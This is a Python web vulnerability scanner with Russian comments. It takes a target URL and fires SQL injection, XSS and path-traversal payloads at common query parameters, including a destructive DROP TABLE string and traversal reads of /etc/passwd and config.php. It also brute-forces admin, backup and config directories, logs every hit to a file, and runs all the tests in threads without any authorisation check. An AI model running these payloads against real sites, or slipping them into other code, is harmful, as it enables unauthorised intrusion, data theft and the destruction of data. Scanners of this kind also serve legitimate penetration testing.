import requests
import threading
import sys
from urllib.parse import urljoin

target = input("URL для тестирования: ")

# SQL Injection тестер
def test_sqli():
    payloads = ["'", "\"", " OR 1=1--", " UNION SELECT 1,2,3--", "'; DROP TABLE users;--"]
    params = ["id", "page", "user", "name", "cat", "product"]
    
    for param in params:
        for payload in payloads:
            try:
                r = requests.get(f"{target}?{param}={payload}", timeout=3)
                if any(err in r.text.lower() for err in ["sql", "mysql", "syntax", "odbc"]):
                    with open("vulns.txt", "a") as f:
                        f.write(f"[SQLi] {target}?{param}={payload}\n")
                    print(f"[+] SQLi найден: {param}={payload}")
            except:
                pass

# XSS тестер
def test_xss():
    payloads = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>"]
    params = ["q", "s", "search", "query", "text"]
    
    for param in params:
        for payload in payloads:
            try:
                r = requests.get(f"{target}?{param}={payload}", timeout=3)
                if payload in r.text:
                    with open("vulns.txt", "a") as f:
                        f.write(f"[XSS] {target}?{param}={payload}\n")
                    print(f"[+] XSS найден: {param}={payload}")
            except:
                pass

# LFI тестер
def test_lfi():
    paths = ["../../../etc/passwd", "../../../windows/win.ini", "../../../config.php"]
    params = ["file", "page", "doc", "include", "path"]
    
    for param in params:
        for path in paths:
            try:
                r = requests.get(f"{target}?{param}={path}", timeout=3)
                if "root:" in r.text or "[fonts]" in r.text or "<?php" in r.text:
                    with open("vulns.txt", "a") as f:
                        f.write(f"[LFI] {target}?{param}={path}\n")
                    print(f"[+] LFI найден: {param}={path}")
            except:
                pass

# Брутфорс директорий
def dir_bruteforce():
    dirs = ["admin", "backup", "config", "uploads", "includes", "tmp", "logs"]
    exts = ["", ".php", ".asp", ".html", ".bak", ".sql"]
    
    for d in dirs:
        for ext in exts:
            try:
                url = urljoin(target, d + ext)
                r = requests.get(url, timeout=2)
                if r.status_code == 200:
                    with open("vulns.txt", "a") as f:
                        f.write(f"[DIR] {url}\n")
                    print(f"[+] Найдено: {url}")
            except:
                pass

# Запуск всех тестов в потоках
threads = []
for func in [test_sqli, test_xss, test_lfi, dir_bruteforce]:
    t = threading.Thread(target=func)
    t.start()
    threads.append(t)

for t in threads:
    t.join()

print("[+] Тестирование завершено. Результаты в vulns.txt")